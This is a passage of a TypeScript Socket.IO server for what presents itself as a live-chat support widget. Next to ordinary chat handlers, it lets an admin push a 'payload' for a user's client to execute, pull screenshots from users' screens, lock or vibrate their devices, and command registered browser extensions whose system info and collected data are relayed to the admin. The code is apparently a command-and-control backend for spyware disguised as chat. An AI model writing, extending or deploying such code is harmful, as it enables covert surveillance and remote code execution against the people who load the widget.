        senderId: null, // Admin messages have no senderId
        receiverId,
        content,
        messageType: type,
        isFromAdmin: true
      });
      
      // Find user socket and send message
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === receiverId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('newMessage', message);
        }
      }
    });

    // Start chat for user
    socket.on('startChatForUser', async (data) => {
      const { userId } = data;
      
      // Update user settings
      await storage.updateUserSettings(userId, { chatEnabled: true });
      
      // Find user socket and initialize chat
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('initChat');
        }
      }
    });

    // Send payload to user
    socket.on('sendPayload', (data) => {
      const { userId, payload } = data;
      
      console.log('[DEBUG] sendPayload received for userId:', userId);
      console.log('[DEBUG] Current connectedUsers:', Array.from(connectedUsers.entries()).map(([socketId, user]) => ({
        socketId,
        userId: user.id,
        username: user.username
      })));
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        console.log('[DEBUG] Found user socket:', userSocket);
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          console.log('[DEBUG] Emitting executePayload to user');
          userSocketObj.emit('executePayload', { payload });
          console.log('[DEBUG] Payload sent successfully');
        } else {
          console.log('[DEBUG] Socket object not found for socketId:', userSocket);
        }
      } else {
        console.log('[DEBUG] User not found in connectedUsers map');
      }
    });

    // Typing indicators
    socket.on('typing', (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      if (adminSocket && !data.isAdmin) {
        adminSocket.emit('userTyping', { userId: user.id, username: user.username });
      } else if (data.isAdmin && data.userId) {
        const userSocket = Array.from(connectedUsers.entries())
          .find(([_, u]) => u.id === data.userId)?.[0];
        
        if (userSocket) {
          const userSocketObj = io.sockets.sockets.get(userSocket);
          if (userSocketObj) {
            userSocketObj.emit('adminTyping');
          }
        }
      }
    });

    socket.on('stopTyping', (data) => {
      const user = connectedUsers.get(socket.id);
      if (!user) return;
      
      if (adminSocket && !data.isAdmin) {
        adminSocket.emit('userStoppedTyping', { userId: user.id });
      } else if (data.isAdmin && data.userId) {
        const userSocket = Array.from(connectedUsers.entries())
          .find(([_, u]) => u.id === data.userId)?.[0];
        
        if (userSocket) {
          const userSocketObj = io.sockets.sockets.get(userSocket);
          if (userSocketObj) {
            userSocketObj.emit('adminStoppedTyping');
          }
        }
      }
    });

    // Vibrate user device
    socket.on('vibrate', (data) => {
      const { userId } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('vibrate');
        }
      }
    });

    // Lock client
    socket.on('lockClient', (data) => {
      const { userId } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('lockChat');
        }
      }
    });

    // Request screenshot from user
    socket.on('requestScreenshot', (data) => {
      console.log('[DEBUG] Screenshot request received from admin for userId:', data.userId);
      const { userId } = data;
      
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        console.log('[DEBUG] Found user socket, sending requestScreenshot to user:', userId);
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('requestScreenshot');
        } else {
          console.log('[DEBUG] ERROR: Could not get socket object for user:', userId);
        }
      } else {
        console.log('[DEBUG] ERROR: No socket found for userId:', userId);
        console.log('[DEBUG] Available users:', Array.from(connectedUsers.entries()).map(([k, v]) => `${k}: ${v.username} (${v.id})`));
      }
    });


    // Handle screenshot captured by user
    socket.on('screenshotCaptured', (data, callback) => {
      console.log('[DEBUG SERVER] Screenshot event received from client');
      console.log('[DEBUG SERVER] Data userId:', data.userId);
      console.log('[DEBUG SERVER] Screenshot data size:', data.screenshot ? data.screenshot.length : 'no screenshot');
      console.log('[DEBUG SERVER] Has pageInfo:', !!data.pageInfo);
      console.log('[DEBUG SERVER] Socket ID:', socket.id);
      console.log('[DEBUG SERVER] Socket rooms:', Array.from(socket.rooms));
      
      // Check admin connections
      const adminRoom = io.sockets.adapter.rooms.get('admin');
      console.log('[DEBUG SERVER] Admin room exists:', !!adminRoom);
      console.log('[DEBUG SERVER] Admin room size:', adminRoom ? adminRoom.size : 0);
      
      if (adminRoom && adminRoom.size > 0) {
        console.log('[DEBUG SERVER] Admin sockets:', Array.from(adminRoom));
      }
      
      console.log('[DEBUG SERVER] Forwarding to admin room...');
      // Forward screenshot to all admin connections
      const result = socket.to('admin').emit('screenshotReceived', data);
      console.log('[DEBUG SERVER] Emit result:', result);
      console.log('[DEBUG SERVER] Screenshot forwarded to admin');
      
      // Send callback response
      if (callback) {
        callback({ success: true, message: 'Screenshot received by server' });
      }
    });

    // Set auto load
    socket.on('setAutoLoad', async (data) => {
      const { userId, autoLoad } = data;
      console.log(`Admin setting AutoLoad for ${userId}: ${autoLoad}`);
      await storage.updateUserSettings(userId, { autoLoad });
      
      // Get user to show name
      const user = await storage.getUser(userId);
      console.log(`AutoLoad updated for ${user?.username || userId}: ${autoLoad}`);
    });
    
    // Handle blocking/unblocking users
    socket.on('blockUser', (data) => {
      const { userId, blocked } = data;
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('userBlocked', { blocked });
        }
      }
    });
    
    // Handle message deletion  
    socket.on('deleteMessage', async (data) => {
      const { messageId } = data;
      // Delete message from database
      await storage.deleteMessage(messageId);
      console.log(`Message deleted: ${messageId}`);
    });
    
    // Handle read receipts
    socket.on('messageRead', (data) => {
      const { messageId } = data;
      // Broadcast read receipt to admin
      io.to('admin').emit('messageRead', { messageId });
    });
    
    // Handle widget theme change
    socket.on('setWidgetTheme', (data) => {
      const { userId, theme } = data;
      const userSocket = Array.from(connectedUsers.entries())
        .find(([_, user]) => user.id === userId)?.[0];
      
      if (userSocket) {
        const userSocketObj = io.sockets.sockets.get(userSocket);
        if (userSocketObj) {
          userSocketObj.emit('themeChange', { theme });
        }
      }
    });

    // Create group chat
    socket.on('createGroupChat', async (data) => {
      const { name, members } = data;
      
      const group = await storage.createGroup({ name, members });
      
      // Notify all group members
      members.forEach((memberId: string) => {
        const memberSocket = Array.from(connectedUsers.entries())
          .find(([_, user]) => user.id === memberId)?.[0];
        
        if (memberSocket) {
          const memberSocketObj = io.sockets.sockets.get(memberSocket);
          if (memberSocketObj) {
            memberSocketObj.emit('joinGroupChat', { groupId: group.id, groupName: name });
          }
        }
      });
      
      // Update admin
      if (adminSocket) {
        const groups = await storage.getAllGroups();
        adminSocket.emit('groupChats', groups);
      }
    });

    // Get chat history (for admin)
    socket.on('getChatHistory', async (data) => {
      const { userId } = data;
      if (!userId) return;
      
      // Get messages between admin and specific user
      const messages = await storage.getMessagesByUsers(userId);
      socket.emit('chatHistory', messages);
    });

    // ===================== EXTENSION HANDLERS =====================
    
    // Extension registration
    socket.on('extension_register', (data) => {
      console.log('[DEBUG] extension_register received:', data);
      const { extensionId, systemInfo } = data;
      
      connectedExtensions.set(socket.id, {
        extensionId,
        socketId: socket.id,
        systemInfo,
        connectedAt: Date.now()
      });
      
      console.log(`[DEBUG] Extension registered: ${extensionId} with socket: ${socket.id}`);
      console.log('[DEBUG] Total connected extensions:', connectedExtensions.size);
      
      // Notify admin panel about new extension
      io.to('admin').emit('extension_connected', {
        extensionId,
        systemInfo,
        socketId: socket.id
      });
    });
    
    // Handle extension data reports
    socket.on('extension_data', (data) => {
      console.log('[DEBUG] extension_data event received:', data);
      const { type, extensionId, data: reportData } = data;
      
      console.log(`[DEBUG] Extension data received: ${type} from ${extensionId}`);
      console.log('[DEBUG] Data content:', reportData ? `${Object.keys(reportData).length} items` : 'no data');
      
      // Forward to admin panel
      const adminData = {
        type,
        extensionId,
        data: reportData,
        timestamp: Date.now()
      };
      
      console.log('[DEBUG] Emitting to admin room, admin socket count:', io.sockets.adapter.rooms.get('admin')?.size || 0);
      io.to('admin').emit('extension_data', adminData);
    });
    
    // Admin sends command to extension
    socket.on('send_extension_command', (data) => {
      console.log('[DEBUG] send_extension_command received:', data);
      const { targetExtensionId, command } = data;
      
      // First check WebSocket extensions
      const wsExtension = wsExtensions.get(targetExtensionId);
      if (wsExtension) {
        console.log('[DEBUG] Sending command to WebSocket extension:', command);
        wsExtension.ws.send(JSON.stringify({
          type: 'extension_command',
          command
        }));
        console.log(`[DEBUG] Command sent to WebSocket extension ${targetExtensionId}: ${command.action}`);
        return;
      }
      
      // Then check Socket.IO extensions (legacy)
      const extensionSocket = Array.from(connectedExtensions.entries())
        .find(([_, ext]) => ext.extensionId === targetExtensionId)?.[0];
      
      console.log('[DEBUG] Looking for extension:', targetExtensionId);
      console.log('[DEBUG] WebSocket extensions:', Array.from(wsExtensions.keys()));
      console.log('[DEBUG] Socket.IO extensions:', Array.from(connectedExtensions.values()).map(e => e.extensionId));
      
      if (extensionSocket) {
        const targetSocket = io.sockets.sockets.get(extensionSocket);
        if (targetSocket) {
          console.log('[DEBUG] Sending command to Socket.IO extension:', command);
          targetSocket.emit('extension_command', command);
          console.log(`[DEBUG] Command sent to Socket.IO extension ${targetExtensionId}: ${command.action}`);
        } else {
          console.log('[DEBUG] Socket not found for extension:', extensionSocket);
        }
      } else {
        console.log('[DEBUG] Extension not found:', targetExtensionId);
        socket.emit('command_error', { 
          error: 'Extension not connected',
          extensionId: targetExtensionId
        });
      }
    });
    
    // Get all connected extensions
    socket.on('get_extensions', () => {
      // Combine WebSocket and Socket.IO extensions
      const socketIOExtensions = Array.from(connectedExtensions.values());
      const webSocketExtensions = Array.from(wsExtensions.entries()).map(([id, ext]) => ({
        extensionId: id,
        systemInfo: ext.systemInfo,
        connectedAt: ext.connectedAt,
        type: 'websocket'
      }));
      
      const allExtensions = [...webSocketExtensions, ...socketIOExtensions];
      console.log('[DEBUG] Sending extensions list:', allExtensions.length, 'extensions');
      socket.emit('extensions_list', allExtensions);
    });

    // Handle disconnect
    socket.on('disconnect', async () => {
      // Check if it's an extension disconnecting
      const extension = connectedExtensions.get(socket.id);
      if (extension) {
        connectedExtensions.delete(socket.id);
        console.log(`Extension disconnected: ${extension.extensionId}`);
        
        // Notify admin panel
        io.to('admin').emit('extension_disconnected', {
          extensionId: extension.extensionId,
          socketId: socket.id
        });
      }
      
      // Check if it's a control widget disconnecting
      const controlUser = controlWidgetUsers.get(socket.id);
      if (controlUser) {
        console.log('[DEBUG] Control widget disconnected:', controlUser.id);
        controlWidgetUsers.delete(socket.id);
        
        // Update control panel
        if (controlSocket) {
          const controlClients = Array.from(controlWidgetUsers.values());
          controlSocket.emit('connectedClients', controlClients);
        }
      }
      
      // Check if control panel disconnecting
      if (socket === controlSocket) {
        console.log('[DEBUG] Control panel disconnected');
        controlSocket = null;
      }
      
      // Check if it's a user disconnecting
      const user = connectedUsers.get(socket.id);
      if (user) {
        await storage.updateUser(user.id, { isOnline: false, socketId: null });
        connectedUsers.delete(socket.id);
        
        // Update admin with new user list (sadece admin'e gönder)
        const users = await storage.getAllUsers();
        if (adminSocket) {
          adminSocket.emit('connectedUsers', users.filter(u => u.isOnline));
        }
        
        console.log(`User disconnected: ${user.username}`);
      }
    });
  });

  return httpServer;
}
